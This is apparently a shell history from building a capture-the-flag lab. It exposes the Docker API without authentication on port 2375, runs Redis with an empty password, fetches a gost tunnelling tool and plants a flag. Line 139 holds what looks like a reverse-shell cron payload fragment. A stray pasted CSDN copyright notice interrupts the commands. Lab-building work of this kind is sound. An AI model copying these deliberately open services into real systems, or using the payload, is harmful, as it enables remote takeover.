    1  ifconfig
    2  ping 172.22.31.201
    3  ls -al /tmp
    4  ifconfig
    5  apt update
    6  apt install docker.io
    7  apt install docker-compose
    8  sed -ri "s#(^ExecStart=/usr/bin/dockerd ).*#ExecStart=/usr/bin/dockerd -H fd:// -H tcp://0.0.0.0:2375 --containerd=/run/containerd/containerd.sock#g" /usr/lib/systemd/system/docker.service
    9  ————————————————
   10  版权声明：本文为CSDN博主「王者丶丿风范」的原创文章，遵循CC 4.0 BY-SA版权协议，转载请附上原文出处链接及本声明。
   11  原文链接：https://blog.csdn.net/w4187402/article/details/119598823
   12  systemctl daemon-reload
   13  systemctl restart docker
   14  systemctfl enable docker
   15  systemctl enable docker
   16  ifconfig
   17  netstat -antp
   18  vim /etc/docker/daemon.json 
   19  vim /usr/lib/systemd/system/docker.service
   20  vim /etc/docker/daemon.json 
   21  ls
   22  vim /usr/lib/systemd/system/docker.service
   23  systemctfl enable docker
   24  systemctl daemon-reload
   25  systemctl restart docker
   26  vim /usr/lib/systemd/system/docker.service
   27  systemctl daemon-reload
   28  systemctl restart docker
   29  netstat -antp
   30  docker network create --driver overlay   portainer_agent_network
   31  docker service create   --name portainer_agent   --network portainer_agent_network   -p 9001:9001/tcp   --mode global   --constraint 'node.platform.os == linux'   --mount type=bind,src=//var/run/docker.sock,dst=/var/run/docker.sock   --mount type=bind,src=//var/lib/docker/volumes,dst=/var/lib/docker/volumes   portainer/agent:2.14.2
   32  sed -ri "s#(^ExecStart=/usr/bin/dockerd ).*#ExecStart=/usr/bin/dockerd -H fd:// -H tcp://0.0.0.0:2375 --containerd=/run/containerd/containerd.sock#g" /usr/lib/systemd/system/docker.service
   33  systemctl daemon-reload
   34  systemctl restart docker
   35  netstat -antp
   36  vim 100.100.0.19:80
   37  vin /usr/lib/systemd/system/docker.service
   38  vim /usr/lib/systemd/system/docker.service
   39  systemctl daemon-reload
   40  systemctl restart docker
   41  vim /usr/lib/systemd/system/docker.service
   42  systemctl daemon-reload
   43  systemctl restart docker
   44  netstat -antp
   45  docker ps
   46  docker ps -a
   47  docker logs redis
   48  docker images
   49  docker run -d -p 6379:6379 --name redis ubuntu:16.04
   50  docker ps
   51  docker ps -a\
   52  docker start ubuntu
   53  docker start redis
   54  docker ps -a\
   55  docker pull ubuntu
   56  docker remove redis
   57  docker rm redis
   58  docker run -d -p 6379:6379 --name redis ubuntu
   59  docker ps
   60  docker ps -a
   61  docker rm redis
   62  docker pull docker pull ubuntu:xenial
   63  docker pull ubuntu:xenial
   64  docker run -d -p 6379:6379 --name redis ubuntu:xenial
   65  docker ps
   66  docker ps -a
   67  docker run -d  --name redis2 ubuntu:xenial
   68  docker ps -a
   69  docker rm redis
   70  docker rm redis2
   71  ls
   72  ifconfig
   73  ls
   74  ifconfig
   75  ls
   76  docker run -d -p 6379:6379 --name redis ubuntu:16.04 bash
   77  ps
   78  docker ps
   79  docker ps -a
   80  docker remove redsi
   81  docker remove redis
   82  docker rm redis
   83  docker run  -p 6379:6379 --name redis ubuntu:16.04 
   84  ls
   85  docker ps
   86  docker rm redis
   87  docker run  -p 6379:6379 --name redis ubuntu:16.04 /bin/bash
   88  ls
   89  docker ps -a
   90  docker start redis
   91  docker ps
   92  docker logs redis
   93  ls
   94  docker logs
   95  docker images
   96  docker pull tutum/hello-world
   97  sudo docker run -d -p 80:80 tutum/hello-world
   98  docker ps
   99  docker stop 30d4d
  100  docker rm 30d4d
  101  docker search tutum
  102  docker pull tutum/redis
  103  docker run -d -p 6379:6379 -e REDIS_PASS="" --name redis  tutum/redis
  104  docker ps
  105  docker ps -a
  106  docker rm redis
  107  docker run -d -p 6379:6379 -e REDIS_PASS="" --name redis  tutum/redis
  108  docker ps
  109  ifconfig
  110  docker ps
  111  docker exec -it 36cb bash
  112  docker logs redis
  113  docker exec -it 36cb bash
  114  ls
  115  cd
  116  ls
  117  ifconfig
  118  cd /etc/
  119  ls
  120  cat cron
  121  ls
  122  cd cron.d
  123  ls
  124  cd ..
  125  ls
  126  cd crontab
  127  ls
  128  cat crontab
  129  cp crontab 1
  130  cat crontab
  131  cat cronta
  132  cat crontab
  133  cat cronta
  134  cat crontab
  135  docker ps -a
  136  docker exec -it redis bash
  137  docker stop redis
  138  docker rm redis
  139  1/9999 0>&1\nxxcron>
  140  docker pull redis/redis-stack
  141  docker run -d --name redis-stack -p 6379:6379  redis/redis-stack:latest
  142  docker ps
  143  docker exec -it 349f bash
  144  ls
  145  cd
  146  ls
  147  cat /etc/issue
  148  ls
  149  docker images
  150  df -h
  151  docker search ju5ton1y
  152  docker pull ju5ton1y/redis
  153  netstat -a tp
  154  netstat -a anntp
  155  ls
  156  ifconfig
  157  netstat -antp
  158  docker ps
  159  docker stop 34a
  160  docker rm 34a
  161  docker images
  162  docker run -d -p 6379:6379 ju5ton1y/redis --name redis
  163  docker ps
  164  docker ps -a
  165  docker rm 105
  166  docker run -d -p 6379:6379 --name redis ju5ton1y/redis 
  167  docker ps
  168  docker exec -it bash a80
  169  docker exec -it 180 bash
  170  docker exec -it a80 bash
  171  docker logs redis
  172  docker exec -it a80 bash
  173  docker ps
  174  docker stop 180
  175  docker stop a80
  176  docker rm a80
  177  docker ps
  178  docker images
  179  docker -d -p 6379:6379 2222:22 --name redis tutum/redis
  180  docker run -d -p 6379:6379 2222:22 --name redis tutum/redis
  181  docker ps -a
  182  docker run -d -p 6379:6379 -p 2222:22 --name redis tutum/redis
  183  docker ps
  184  docker exec -it 4387 bash
  185  ls
  186  docker exec -it 4e87 bash
  187  docker logs redis
  188  docker exec -it 4e87 bash
  189  docker restart redis
  190  docker exec -it 4e87 bash
  191  docker restart redis
  192  docker exec -it 4e87 bash
  193  docker restart redis
  194  docker exec -it 4e87 bash
  195  docker exec -it 349f bash
  196  docker ps
  197  docker exec reids bash
  198  docker exec it reids bash
  199  docker exec -it reids bash
  200  docker exec -it redis bash
  201  docker logs redis
  202  docker exec -it redis bash
  203  ls
  204  ifconfig
  205  ifconfig
  206  docker ps -a
  207  docker stop reids
  208  docker stop redis
  209  docker rm redis
  210  ifconfig
  211  docker images
  212  docker run -d -p 2222:22 -p 6379:6379 --name redis redis/redis-stack
  213  docker ps 
  214  docker logs a89
  215  docker s
  216  docker ps
  217  docker exec -it a89 bash
  218  wget http://172.20.1.101:8989/gost-linux-amd64-2.11.2
  219  ls
  220  screen -
  221  apt install screen
  222  screen -R gost
  223  ls
  224  ifconfig
  225  history
  226  echo flag{3ff120b9-33b8-166d-58da-5baf74e59663} >/flag
  227  ls
  228  ls -alh /flag
  229  cat /flag
  230  ls -laih